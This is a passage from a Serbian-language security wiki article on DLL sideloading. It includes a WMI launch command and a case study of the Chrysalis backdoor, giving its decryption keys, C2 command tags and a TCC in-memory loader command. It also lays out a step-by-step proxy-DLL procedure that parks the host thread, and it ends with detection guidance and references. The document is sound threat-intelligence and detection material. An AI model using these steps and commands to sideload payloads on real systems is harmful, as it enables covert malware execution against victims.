- **Pokretanje putem WMI/CIM:** Pokrenite EXE putem WMI-ja tako da telemetrija prikazuje proces koji je kreirao CIM dok učitava DLL koji se nalazi u istom direktorijumu:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Radi sa binarnim datotekama koje daju prednost lokalnim DLL-ovima (npr. `intelbq.exe`, `nearby_share.exe`); payload (npr. Remcos) izvršava se pod imenom pouzdane datoteke.

- **Otkrivanje:** Podesite upozorenje za `forfiles` kada se `/p`, `/m` i `/c` pojave zajedno; to je neuobičajeno van administratorskih skripti.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Studija slučaja: NSIS dropper + sideloading kroz Bitdefender Submission Wizard (Chrysalis)

U nedavnom upadu grupe Lotus Blossom zloupotrebljen je pouzdan lanac ažuriranja za isporuku droppera upakovanog pomoću NSIS-a, koji je pripremio sideloading DLL-a i payload-e koji se u potpunosti izvršavaju u memoriji.<sup>[[13]](#references)</sup>

Tok napada
- `update.exe` (NSIS) pravi `%AppData%\Bluetooth`, označava ga kao **HIDDEN**, smešta preimenovani Bitdefender Submission Wizard `BluetoothService.exe`, zlonamerni `log.dll` i šifrovani blob `BluetoothService`, a zatim pokreće EXE datoteku.
- EXE datoteka domaćina uvozi `log.dll` i poziva `LogInit`/`LogWrite`. `LogInit` učitava blob mapiranjem u memoriju; `LogWrite` ga dešifruje prilagođenim tokom zasnovanim na LCG-u (konstante **0x19660D** / **0x3C6EF35F**, ključni materijal izveden iz prethodnog heša), prepisuje sadržaj bafera dešifrovanim shellcode-om, oslobađa privremene resurse i prelazi na njegovo izvršavanje.
- Da bi izbegao IAT, loader pronalazi API-je heširanjem imena izvoza pomoću **FNV-1a osnove 0x811C9DC5 + prostog broja 0x1000193**, zatim primenjuje mešanje nalik Murmuru (**0x85EBCA6B**) i upoređuje rezultat sa ciljnim heševima kojima je dodata so.

Glavni shellcode (Chrysalis)
- Dešifruje glavni modul nalik PE datoteci ponavljanjem operacija sabiranja/XOR-a/oduzimanja uz ključ `gQ2JR&9;` tokom pet prolaza, a zatim dinamički učitava `Kernel32.dll` → `GetProcAddress` da dovrši razrešavanje uvoza.
- Tokom izvršavanja rekonstruiše stringove sa imenima DLL-ova transformacijama rotacije bitova/XOR-a za svaki znak, a zatim učitava `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Koristi drugi mehanizam za pronalaženje funkcija koji prolazi kroz **PEB → InMemoryOrderModuleList**, obrađuje svaku tabelu izvoza u blokovima od 4 bajta uz mešanje nalik Murmuru i pribegava funkciji `GetProcAddress` samo ako ne pronađe heš.

Ugrađena konfiguracija i C2
- Konfiguracija se nalazi unutar smeštene datoteke `BluetoothService` na **ofsetu 0x30808** (veličina **0x980**) i dešifruje se algoritmom RC4 pomoću ključa `qwhvb^435h&*7`, čime se otkrivaju C2 URL i User-Agent.
- Beacon poruke formiraju profil računara sa poljima razdvojenim tačkama, dodaju oznaku `4Q` na početak, a zatim šifruju sadržaj algoritmom RC4 pomoću ključa `vAuig34%^325hGV` pre `HttpSendRequestA` preko HTTPS-a. Odgovori se dešifruju algoritmom RC4 i usmeravaju prema oznaci (`4T` shell, `4V` izvršavanje procesa, `4W/4X` upis datoteke, `4Y` čitanje/eksfiltracija, `4\\` deinstalacija, `4` popis diskova/datoteka + slučajevi prenosa u segmentima).
- Režim izvršavanja određuju CLI argumenti: bez argumenata = uspostavljanje perzistencije (servis/Run ključ) koja upućuje na `-i`; `-i` ponovo pokreće sopstvenu datoteku sa `-k`; `-k` preskače instalaciju i pokreće payload.

Uočeni alternativni loader
- U istom upadu smešten je i Tiny C Compiler i izvršen `svchost.exe -nostdlib -run conf.c` iz `C:\ProgramData\USOShared\`, uz `libtcc.dll` pored njega. C izvorni kod koji je dostavio napadač sadržao je ugrađeni shellcode, koji je kompajliran i pokrenut u memoriji bez upisivanja PE datoteke na disk. Postupak se može ponoviti pomoću:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Ova faza kompajliranja i pokretanja zasnovana na TCC-u uvozila je `Wininet.dll` tokom izvršavanja i preuzimala shellcode druge faze sa URL-a ugrađenog u kod, pružajući fleksibilan loader koji se predstavlja kao pokretanje kompajlera.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Učitavanje DLL-a uz potpisani host pomoću prosleđivanja izvezenih funkcija + zadržavanje glavne niti hosta

Neki lanci učitavanja DLL-a uz aplikaciju dodaju **mere za stabilnost** kako bi legitimni host ostao aktivan dovoljno dugo da se kasnije faze pravilno učitaju, umesto da se sruši nakon učitavanja zlonamernog DLL-a.<sup>[[11]](#references)</sup>

Uočeni obrazac
- Postaviti pouzdani EXE pored zlonamernog DLL-a, koristeći očekivano ime zavisnosti, kao što je `version.dll`.
- Zlonamerni DLL **prosleđuje svaku očekivanu izvezenu funkciju** stvarnom sistemskom DLL-u (na primer `%SystemRoot%\\System32\\version.dll`), tako da razrešavanje uvoza i dalje uspeva, a proces hosta nastavlja da radi.
- Nakon učitavanja, zlonamerni DLL **menja ulaznu tačku hosta** tako da glavna nit ulazi u beskonačnu petlju `Sleep`, umesto da se završi ili izvršava putanje koda koje bi okončale proces.
- Nova nit obavlja stvarni zlonamerni posao: dešifruje ime ili putanju DLL-a sledeće faze (RC4/XOR su česti), a zatim ga pokreće pomoću `LoadLibrary`.

Zašto je ovo važno
- Uobičajeno prosleđivanje funkcija DLL-a čuva kompatibilnost API-ja, ali ne garantuje da će host ostati aktivan dovoljno dugo za kasnije faze.
- Zadržavanje glavne niti u `Sleep(INFINITE)` jednostavan je način da potpisani proces ostane aktivan dok loader u radnoj niti obavlja dešifrovanje, pripremu naredne faze ili početno uspostavljanje mrežne veze.
- Potraga samo za sumnjivim `DllMain` može da propusti ovaj obrazac ako se relevantno ponašanje javlja nakon izmene ulazne tačke hosta i pokretanja sekundarne niti.

Minimalni postupak
1. Kopirati potpisani EXE hosta i utvrditi koji DLL učitava iz lokalnog direktorijuma.
2. Napraviti proxy DLL koji izvozi iste funkcije i prosleđuje ih legitimnom DLL-u.
3. U `DllMain(DLL_PROCESS_ATTACH)` kreirati radnu nit.
4. Iz te niti izmeniti ulaznu tačku hosta ili početnu rutinu glavne niti tako da se izvršava u petlji na `Sleep`.
5. Dešifrovati ime/konfiguraciju DLL-a sledeće faze i pozvati `LoadLibrary` ili ručno mapirati payload.

Smernice za odbrambenu analizu
- Potpisani procesi koji učitavaju `version.dll` ili slične često korišćene biblioteke iz sopstvenog direktorijuma aplikacije umesto iz `System32`.
- Izmene memorije na ulaznoj tački procesa ubrzo nakon učitavanja slike, naročito skokovi/pozivi preusmereni na `Sleep`/`SleepEx`.
- Niti koje kreira proxy DLL, a koje odmah pozivaju `LoadLibrary` za drugi DLL čije je ime dešifrovano.
- Proxy DLL-ovi koji izvoze sve funkcije, postavljeni pored izvršnih datoteka dobavljača u upisivim direktorijumima za pripremu, kao što su `ProgramData`, `%TEMP%` ili putanje raspakovanih arhiva.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Red Canary – Obaveštajni uvidi: januar 2026.](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Eskalacija privilegija pomoću TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL hijacking u Windowsu. Jednostavan primer u C-u.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore postavlja novi malver usmeren na Evropu](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Kada se DLL hijacking susretne sa Windows pomoćnim alatima](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitalni dvojnici: anatomija promenljivih kampanja lažnog predstavljanja koje distribuiraju Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Interesi koji se prepliću: analiza grupa pretnji usmerenih na vladu jedne zemlje jugoistočne Azije](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Unutar Ink Dragon-a: otkrivanje mreže za prosleđivanje i unutrašnjeg funkcionisanja prikrivene napadačke operacije](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis backdoor: detaljna analiza Lotus Blossom skupa alata](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → lanac DLL hijacking-a](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Praćenje špijunskih kampanja iranske APT grupe Screening Serpens iz 2026.](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – element `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – element `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – element `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – element `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – element `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – element `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Brzo i žestoko: operacije Nimbus Manticore tokom iranskog sukoba](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Radnje zadatka](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 cilja vlade i kritičnu infrastrukturu jugoistočne Azije](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstrukcija i otkrivanje DLL hijacking-a redosleda pretrage u Windowsu pomoću Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Izrada nativnih biblioteka pomoću Native AOT-a](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Nativne izvezene funkcije uz Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Redosled pretrage biblioteka sa dinamičkim povezivanjem](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Otkrivanje varijante SectopRAT-a ugrađene u legitiman softver](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Krađa LIGHTSHOW-a (prvi deo)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operacija FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader: .NET okvir za učitavanje zasnovan na XAML-u](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks zloupotrebljava mehanizam promocije brenda Sogou Input Method-a](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
